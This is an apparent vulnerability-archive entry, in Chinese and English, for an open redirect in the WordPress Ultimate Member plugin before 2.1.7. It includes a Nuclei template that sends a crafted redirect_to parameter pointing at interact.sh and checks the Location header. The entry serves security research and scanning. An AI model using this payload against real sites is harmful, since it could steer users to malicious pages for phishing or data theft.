---
title: 'ultimatemember-open-redirect: WordPress Ultimate Member <2.1.7 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: ultimatemember
product: WordPress Ultimate Member
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ultimatemember-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/5ADq9gTQFj0NHBAg-kgo23SdplSBuqZnT4Dz8_yjQ2VPBXGTlTEroUC08LK2-p6179Gwa15mIdtzwP_5YxguRbaB3bZsOp2-Ujk1OS6nHvHf38aO5i5epw
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ultimate-member/ultimate-member-216-open-redirect
- https://wpscan.com/vulnerability/504f896c-44bb-4452-a66a-e15fc508e6c2/
- https://github.com/H4de5-7/vulnerabilities/blob/main/Ultimate%20Member%20%3C%3D%202.3.1%20-%20Open%20Redirect.md
- https://www.acunetix.com/vulnerabilities/web/wordpress-ultimate-member-plugin-url-redirection-to-untrusted-site-open-redirect-vulnerability-cve-2022-1209/
- https://nvd.nist.gov/vuln/detail/CVE-2022-1209
- https://wp-safety.org/vulnerabilities/ultimate-member-open-redirect
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-ultimate-member-user-profile-registration-login-member-directory-content-restriction-membership-open-redirect-2-1-6
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-ultimate-member-plugin-231-open-redirect-vulnerability_12493
---

# ultimatemember-open-redirect: WordPress Ultimate Member <2.1.7 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5ADq9gTQFj0NHBAg-kgo23SdplSBuqZnT4Dz8_yjQ2VPBXGTlTEroUC08LK2-p6179Gwa15mIdtzwP_5YxguRbaB3bZsOp2-Ujk1OS6nHvHf38aO5i5epw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Ultimate Member
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Ultimate Member plugin before 2.1.7 contains an open redirect vulnerability on the registration and login pages via the "redirect_to" GET parameter. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: ultimatemember-open-redirect

info:
  name: WordPress Ultimate Member <2.1.7 - Open Redirect
  author: 0x_Akoko
  severity: medium
  description: WordPress Ultimate Member plugin before 2.1.7 contains an open redirect vulnerability on the registration and login pages via the "redirect_to" GET parameter. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  remediation: Fixed in 2.1.7.
  reference:
    - https://wpscan.com/vulnerability/97823f41-7614-420e-81b8-9e735e4c203f
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: wp-plugin,redirect,wordpress,wpscan,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/register/?redirect_to=https://interact.sh/"

    matchers:
      - type: regex
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
        part: header
# digest: 4a0a00473045022058094e98802898b702ed2cded5c94b9ae3cd94755a6963cf2c2c692a68334c65022100d4021582898ca8f199cafa009aa3d609a0fc7c803225e2bd31caed38aa3b0cd3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ultimatemember-open-redirect-wordpress-ultimate-member-2-1-7-open-redirect.yaml`](../../pocs/2025/2025_ultimatemember-open-redirect-wordpress-ultimate-member-2-1-7-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ultimatemember-open-redirect.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ultimate-member/ultimate-member-216-open-redirect
- https://wpscan.com/vulnerability/504f896c-44bb-4452-a66a-e15fc508e6c2/
- https://github.com/H4de5-7/vulnerabilities/blob/main/Ultimate%20Member%20%3C%3D%202.3.1%20-%20Open%20Redirect.md
- https://www.acunetix.com/vulnerabilities/web/wordpress-ultimate-member-plugin-url-redirection-to-untrusted-site-open-redirect-vulnerability-cve-2022-1209/
- https://nvd.nist.gov/vuln/detail/CVE-2022-1209
- https://wp-safety.org/vulnerabilities/ultimate-member-open-redirect
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-ultimate-member-user-profile-registration-login-member-directory-content-restriction-membership-open-redirect-2-1-6
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-ultimate-member-plugin-231-open-redirect-vulnerability_12493
